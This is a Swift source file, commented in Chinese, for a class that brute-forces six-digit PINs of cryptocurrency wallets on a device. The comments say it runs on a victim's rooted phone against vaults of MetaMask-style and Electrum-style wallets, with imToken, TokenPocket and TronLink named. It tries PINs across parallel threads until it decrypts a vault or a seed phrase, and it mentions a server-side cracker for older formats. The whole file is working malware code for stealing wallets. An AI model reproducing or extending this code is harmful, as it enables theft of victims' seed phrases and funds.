import Foundation
import CommonCrypto
import CryptoKit

/// 设备端 PIN 穷举
///
/// 为什么必须在设备上做：
///   imToken / TokenPocket / TronLink 的 PIN 往往和设备安全区/Keychain 里的材料一起派生，
///   把 vault 文件拷到服务器也解不开 —— 只能在受害者手机上跑（root 后读容器 + 借用 App 的派生逻辑）。
///
/// 覆盖两种可离线验证的形态：
///   · MetaMask 系：PBKDF2-SHA256(pin, salt, iters) → AES-256-GCM(salt/iv/data)
///   · Electrum 系：PBKDF2 → AES-256-CBC（PKCS7）
final class PinBrute {
    static let shared = PinBrute()

    private let lock = NSLock()
    private var found: String?

    private func snapshot() -> String? {
        lock.lock(); defer { lock.unlock() }
        return found
    }

    private func setFound(_ pw: String) {
        lock.lock(); found = pw; lock.unlock()
    }

    // MARK: - 对外

    /// MetaMask 风格：data = ciphertext || tag(16)
    func crackMetaMask(salt: Data, iv: Data, data: Data,
                       iters: Int = 10000, digits: Int = 6,
                       threads: Int = 8, deadline: Date? = nil) -> String? {
        found = nil
        forEachCandidate(digits: digits, threads: threads, deadline: deadline) { pw in
            guard let pt = Self.gcmOpen(pw: pw, salt: salt, iv: iv, ct: data, iters: iters) else {
                return false
            }
            // 明文里应出现 JSON 关键字
            if let s = String(data: pt, encoding: .utf8), s.contains("{") {
                self.setFound(pw)
                return true
            }
            return false
        }
        return snapshot()
    }

    /// Electrum 风格：salt(8) + iv(16) + ciphertext，PBKDF2-HMAC-SHA256 102400
    func crackElectrum(blob: Data, iters: Int = 102400, digits: Int = 6,
                       threads: Int = 8) -> String? {
        guard blob.count > 24 else { return nil }
        let salt = blob.subdata(in: 0..<8)
        let iv = blob.subdata(in: 8..<24)
        let ct = blob.subdata(in: 24..<blob.count)
        found = nil
        forEachCandidate(digits: digits, threads: threads) { pw in
            guard let pt = Self.cbcOpen(pw: pw, salt: salt, iv: iv, ct: ct, iters: iters) else {
                return false
            }
            let s = String(data: pt, encoding: .utf8) ?? ""
            if s.split(separator: " ").count >= 12 {
                self.setFound(pw)
                return true
            }
            return false
        }
        return snapshot()
    }

    // MARK: - 并发调度

    private func forEachCandidate(digits: Int, threads: Int, deadline: Date? = nil,
                                  body: @escaping (String) -> Bool) {
        let total = Int(pow(10.0, Double(digits)))
        let chunk = max(1, total / (threads * 4))
        let q = DispatchQueue(label: "pin.brute", attributes: .concurrent)
        let g = DispatchGroup()
        var start = 0
        while start < total {
            let lo = start
            let hi = min(start + chunk, total)
            q.async(group: g) {
                if self.snapshot() != nil { return }
                for n in lo..<hi {
                    if self.snapshot() != nil { return }
                    if let dl = deadline, Date() > dl { return }
                    let pw = String(format: "%0\(digits)d", n)
                    if body(pw) { return }
                }
            }
            start = hi
        }
        g.wait()
    }

    // MARK: - 密码学

    static func pbkdf2(pw: String, salt: Data, iters: Int, len: Int = 32) -> Data? {
        var out = Data(count: len)
        let pwData = Data(pw.utf8)
        let status = out.withUnsafeMutableBytes { outBuf -> Int32 in
            guard let outPtr = outBuf.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return salt.withUnsafeBytes { saltBuf -> Int32 in
                guard let saltPtr = saltBuf.bindMemory(to: UInt8.self).baseAddress else { return -1 }
                return pwData.withUnsafeBytes { pwBuf -> Int32 in
                    guard let pwPtr = pwBuf.bindMemory(to: Int8.self).baseAddress else { return -1 }
                    return CCKeyDerivationPBKDF(
                        CCPBKDFAlgorithm(kCCPBKDF2), pwPtr, pwData.count,
                        saltPtr, salt.count, CCPseudoRandomAlgorithm(kCCPRFHmacAlgSHA256),
                        UInt32(iters), outPtr, len)
                }
            }
        }
        return status == kCCSuccess ? out : nil
    }

    /// AES-256-GCM 解密（nonce 支持 12/16 字节，走 CommonCrypto 以兼容老钱包）
    static func gcmOpen(pw: String, salt: Data, iv: Data, ct: Data, iters: Int) -> Data? {
        guard ct.count > 16, let key = pbkdf2(pw: pw, salt: salt, iters: iters) else { return nil }
        let cipher = ct.prefix(ct.count - 16)
        let tag = ct.suffix(16)

        // Swift 的 CommonCrypto 没有公开 GCM 接口（kCCModeGCM / CCCryptorGCM* 都不可见），
        // 所以这里只用 CryptoKit，并且要求 12 字节 nonce。
        // 16 字节 IV 的老钱包（部分 MetaMask 版本）交给服务端 Python 爆，设备端跳过。
        guard iv.count == 12 else { return nil }
        do {
            let box = try AES.GCM.SealedBox(nonce: AES.GCM.Nonce(data: iv),
                                            ciphertext: cipher, tag: tag)
            return try AES.GCM.open(box, using: SymmetricKey(data: key))
        } catch { return nil }
    }
    /// AES-256-CBC（Electrum）
    static func cbcOpen(pw: String, salt: Data, iv: Data, ct: Data, iters: Int) -> Data? {
        guard let key = pbkdf2(pw: pw, salt: salt, iters: iters), ct.count % 16 == 0 else { return nil }
        var out = Data(count: ct.count + 16)
        var moved = 0
        let outCap = out.count          // 提前取出，避免闭包里读 out.count 造成访问冲突
        let status = out.withUnsafeMutableBytes { outBuf -> Int32 in
            ct.withUnsafeBytes { ctBuf -> Int32 in
                iv.withUnsafeBytes { ivBuf -> Int32 in
                    key.withUnsafeBytes { keyBuf -> Int32 in
                        CCCrypt(CCOperation(kCCDecrypt), CCAlgorithm(kCCAlgorithmAES),
                                CCOptions(0), keyBuf.baseAddress, key.count,
                                ivBuf.baseAddress, ctBuf.baseAddress, ct.count,
                                outBuf.baseAddress, outCap, &moved)
                    }
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        // PKCS7 去填充
        var d = out.prefix(moved)
        if let last = d.last, last > 0, last <= 16, d.count >= Int(last) { d = d.dropLast(Int(last)) }
        return Data(d)
    }
}
